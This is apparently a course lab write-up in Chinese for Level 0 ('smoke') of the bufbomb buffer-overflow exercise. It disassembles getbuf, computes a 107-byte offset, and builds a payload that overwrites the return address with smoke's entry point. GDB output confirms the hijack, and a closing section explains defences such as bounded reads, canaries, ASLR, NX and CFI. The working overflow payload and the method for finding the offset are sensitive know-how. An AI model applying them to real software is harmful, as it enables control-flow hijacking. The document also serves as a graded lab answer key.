# smoke（必做）程序没有崩溃能证明内存安全吗？

[实验五 2.1](../实验五.pdf) 指定第一关 smoke，对应[缓冲区溢出攻击实验说明](../materials/题目_缓冲区溢出攻击.pdf)的 Level 0。原题的要求是：让 `getbuf` 执行它的 `return` 语句后运行 `smoke` 的代码，而不是回到 `test` 继续执行。下面的地址、寄存器和输出来自 2026-12-26 在 SSH 服务器上对 `materials/bufbomb` 的复核；运行使用的 userid 是仓库 Makefile 的默认值 `20241003223`。

## 返回地址原本是谁

题目给出的 `test` 只用两条语句与本题有关：

```c
val = getbuf();

/* Check for corrupted stack */
if (local != uniqueval()) {
    ...
}
```

`test` 在调用 `getbuf` 之后还会读 `%eax` 并把返回值存起来，所以正常返回位置是 `call` 的下一条指令。反汇编中这一段是：

```sh
objdump -M att --no-show-raw-insn --disassemble=test materials/bufbomb
```

```asm
8049577: call   80499c8 <uniqueval>
804957c: mov    %eax,-0x10(%ebp)
804957f: call   8049c3e <getbuf>
8049584: mov    %eax,-0xc(%ebp)
8049587: call   80499c8 <uniqueval>
```

`call` 把下一条指令的地址 `0x8049584` 压入栈，`getbuf` 的 `ret` 正常情况下就会取回它。只要保存下来的返回地址被覆盖成 `smoke` 的入口，`ret` 后就会从 `smoke` 开始执行。

## getbuf 的缓冲区和返回地址相隔多远

```sh
objdump -M att --no-show-raw-insn --disassemble=getbuf materials/bufbomb
```

```asm
08049c3e <getbuf>:
 8049c3e: push   %ebp
 8049c3f: mov    %esp,%ebp
 8049c41: sub    $0x68,%esp
 8049c44: sub    $0xc,%esp
 8049c47: lea    -0x67(%ebp),%eax
 8049c4a: push   %eax
 8049c4b: call   8049709 <Gets>
 8049c50: add    $0x10,%esp
 8049c53: mov    $0x1,%eax
 8049c58: leave
 8049c59: ret
```

函数为局部空间减去 `0x68`，但传给 `Gets` 的缓冲区首地址是 `-0x67(%ebp)`，因此数组的第一个字节在 `$ebp-0x67`，最后一个字节在 `$ebp-1`，共 `0x67`（103）字节。紧接着 `$ebp` 处是调用者保存的旧帧指针，`$ebp+4` 处就是返回地址。

从缓冲区首字节到返回地址需要跨过：

```text
0x67 字节的缓冲区 + 4 字节的保存 %ebp = 0x6b = 107 字节
```

所以前 107 个字节是填充，第 108 到第 111 个字节覆盖返回地址。`leave` 会先把 `%esp` 设为 `%ebp`、弹出我们写在 `$ebp` 处的四个 `0x41` 字节（因此 `%ebp` 变成 `0x41414141`），随后 `ret` 从 `$ebp+4` 取出下一个四字节地址。`smoke` 一开始会重新设置自己的 `%ebp`，也不返回调用者，所以这个被破坏的旧 `%ebp` 在本题不会妨碍执行。

## 把返回地址改成 smoke 的入口

```sh
objdump -M att --no-show-raw-insn --disassemble=smoke materials/bufbomb
```

```asm
080493d5 <smoke>:
 80493d5: push   %ebp
 80493d6: mov    %esp,%ebp
 80493d8: sub    $0x8,%esp
 80493db: sub    $0xc,%esp
 80493de: push   $0x804b047
 80493e3: call   8049120 <puts@plt>
 80493e8: add    $0x10,%esp
 80493eb: sub    $0xc,%esp
 80493ee: push   $0x0
 80493f0: call   8049dbb <validate>
 80493f5: add    $0x10,%esp
 80493f8: sub    $0xc,%esp
 80493fb: push   $0x0
 80493fd: call   8049130 <exit@plt>
```

`smoke` 的入口地址是 `0x080493d5`，它不读取任何栈参数，打印 `0x804b047` 处的 `"Smoke!: You called smoke()"`，调用 `validate(0)`，最后调用 `exit(0)`。程序退出前不会用到我们填在旧 `%ebp` 处的垃圾值。

`0x080493d5` 这个 32 位地址要用小端序写入内存：最低位字节放在最低地址，得到

```text
d5 93 04 08
```

于是 [make_payload.py](make_payload.py) 构造的原始字节就是 `b"A" * 107 + b"\xd5\x93\x04\x08"`。构建产生的 `build/t01-smoke.hex` 用十六进制文本保存同样 111 个字节：

```sh
cd labs/lab05
make -B build/t01-smoke.hex
head -c 120 build/t01-smoke.hex
```

```text
41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41
```

这串十六进制文本的最后四个字节是 `d5 93 04 08`。这里不需要向栈上写机器指令，因为本题只改变了返回地址。

## 用原程序验证

```sh
make -B build/t01-smoke.hex
materials/hex2raw < build/t01-smoke.hex > /tmp/lab05-smoke.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-smoke.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Smoke!: You called smoke()
VALID
NICE JOB!
exit=0
```

出现 `Smoke!: You called smoke()` 和 `VALID` 才说明程序进入了要求的函数。这次进程确实正常结束，退出状态也是 0，但 **控制流已经不再按 `test` 的调用返回路径执行**。把最后四个字节换成无效地址 `0xdeadbeef`、仍用 107 字节填充时，程序打印 `Ouch!: You caused a segmentation fault!`，随后由程序自己的处理函数结束；可见同样是覆盖返回地址，换一个目标就表现为段错误。因此“没有崩溃”只能说明这一次进入了某个可以继续执行的位置，不能证明没有发生越界写或控制流劫持。

## 在 GDB 中看返回地址被改写

先在 `getbuf` 调用 `Gets` 前、调用后和 `smoke` 入口各设一个断点，然后运行：

```gdb
set pagination off
break *0x8049c4b
break *0x8049c50
break *0x80493d5
run -u 20241003223 < /tmp/lab05-smoke.raw
x/wx $ebp+4
continue
x/wx $ebp+4
p/x ($ebp+4)-($ebp-0x67)
continue
p/x $eip
continue
```

这次运行的关键输出为：

```text
Breakpoint 1, 0x08049c4b in getbuf ()
0x556833c4 <_reserved+1033156>:	0x08049584
Breakpoint 2, 0x08049c50 in getbuf ()
0x556833c4 <_reserved+1033156>:	0x080493d5
$1 = 0x6b
Breakpoint 3, 0x080493d5 in smoke ()
$2 = 0x80493d5
```

`0x8049c4b` 停在 `call Gets` 之前，`$ebp+4` 里仍是 `test` 中 `call getbuf` 的下一条指令 `0x08049584`。`0x8049c50` 停在 `Gets` 返回之后，同一个槽已经变成 `0x080493d5`；它同时确认 `$ebp+4` 与缓冲区起点相差 `0x6b` 字节。第三个断点停在 `smoke` 的第一条指令，说明 `leave` 和 `ret` 把控制权交给了 `smoke`。继续运行会打印上面看到的 `Smoke!` 消息并退出。这两个地址是这次运行的栈地址，实际数值会随环境和调试方式改变；稳定的是 107 字节的帧内偏移和 ET_EXEC 下固定的 `smoke` 入口。

## 为什么这次能改写成功

`getbuf` 使用的 `Gets` 不检查目标容量：它一直读到换行为止，把每个字节写入从 `-0x67(%ebp)` 开始的内存。`sub $0x68,%esp` 只分配了空间，没有把容量传给 `Gets`。这是溢出能够覆盖保存的 `%ebp` 和返回地址的直接原因。

围绕这类控制流劫持，常见的防护分别处理不同的环节：

- **限制写入长度**：用 `fgets(buf, sizeof buf, stdin)` 等会接收目标大小的接口，并检查读入的长度和截断情况。这是直接堵住本题根因的改法。
- **栈保护（canary）**：在缓冲区和保存的返回地址之间放一个随机值，函数返回前比较它是否改变。这个 `bufbomb` 的 `getbuf` 反汇编中没有这种检查；可以用 `-fstack-protector` 等编译选项加入。
- **PIE 与 ASLR**：让代码地址和栈地址的基址随机化，使写死的 `0x080493d5` 和依赖绝对栈地址的布置不再可靠。但同一函数内部的相对偏移仍可用于构造输入，若程序另有地址泄漏，随机化也可能被绕过。它不能替代边界检查。本实验的 `bufbomb` 是 ET_EXEC，代码地址固定。
- **NX**：栈不可执行时，注入到栈上的机器指令不能直接运行。本题没有执行栈上的新代码：它只是把 `ret` 的目标换成了程序已有的 `smoke`，所以 NX 不会阻止这种 ret2text 式的控制流改变。`readelf -W -l materials/bufbomb` 显示 `GNU_STACK` 为 `RW`。
- **控制流完整性**：限制间接转移只能去预先允许的目标，可增加改写返回地址的难度；它也需要编译器、链接器和运行时配合。

这些是不同层面的纵深防御。对本题而言，最直接的一步仍然是 `Gets` 不受限的复制。只要保留了无边界写，单靠“程序最后正常退出”判断安全就会漏掉已经发生的破坏。

[源码](make_payload.py) · [配套说明](../details/t01-smoke.md) · [实验目录](../README.md)
